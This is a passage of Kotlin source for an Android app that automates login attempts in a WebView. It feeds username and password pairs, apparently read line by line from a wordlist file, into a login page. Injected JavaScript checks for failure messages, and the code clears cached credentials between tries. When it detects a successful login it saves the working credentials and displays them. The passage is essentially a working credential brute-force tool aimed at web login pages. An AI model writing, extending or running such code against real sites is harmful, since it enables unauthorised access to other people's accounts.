            "lower.includes('password is incorrect')||" +
            "lower.includes('please try again')||" +
            "lower.includes('wrong password')||" +
            "lower.includes('login failed');" +
            "return JSON.stringify({passVisible:passVisible,failed:failed});})();"

        webView.evaluateJavascript(inspectJs) { rawJson ->
            if (!isRunning || isPaused) return@evaluateJavascript

            val cleaned = rawJson
                ?.trim()
                ?.removeSurrounding("\"")
                ?.replace("\\\"", "\"")
                ?.replace("\\\\", "\\") ?: ""

            var passVisible = true
            var failed = false

            try {
                val obj = JSONObject(cleaned)
                passVisible = obj.optBoolean("passVisible", true)
                failed = obj.optBoolean("failed", false)
            } catch (_: Exception) {
                passVisible = true
                failed = false
            }

            if (failed) {
                WebViewDatabase.getInstance(this).clearHttpAuthUsernamePassword()
                currentIndex++
                if (initialUrl.isNotEmpty() && currentUrl != initialUrl) {
                    webView.loadUrl(initialUrl)
                    handler.postDelayed({
                        if (isRunning && !isPaused) runNextAttempt()
                    }, 900)
                } else {
                    runNextAttempt()
                }
                return@evaluateJavascript
            }

            val urlLooksLikeLogin = currentUrl.contains("login", ignoreCase = true) ||
                    currentUrl.contains("auth", ignoreCase = true)

            if (!passVisible && !urlLooksLikeLogin && currentUrl.isNotEmpty()) {
                onSuccessFound(testedUser, testedPass)
            } else {
                currentIndex++
                runNextAttempt()
            }
        }
    }

    private fun onSuccessFound(user: String, pass: String) {
        val finalUser = if (user.isBlank()) "admin" else user
        val pageUrl = webView.url ?: etUrl.text.toString()
        saveCredential("اختبار", pageUrl, finalUser, pass)
        stopTesting("تم الدخول! User: $finalUser | Pass: $pass")
        AlertDialog.Builder(this)
            .setTitle("تم العثور على البيانات الصحيحة")
            .setMessage("اسم المستخدم: $finalUser\nكلمة المرور: $pass\n(تم الحفظ في قائمة الرمز)")
            .setPositiveButton("حسناً", null)
            .show()
    }

    private fun readLinesFromUri(uri: Uri): List<String> {
        val list = mutableListOf<String>()
        try {
            contentResolver.openInputStream(uri)?.use { inputStream ->
                BufferedReader(InputStreamReader(inputStream)).use { reader ->
                    var line: String?
                    while (reader.readLine().also { line = it } != null) {
                        val trimmed = line!!.trim()
                        if (trimmed.isNotEmpty()) list.add(trimmed)
                    }
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return list
    }
}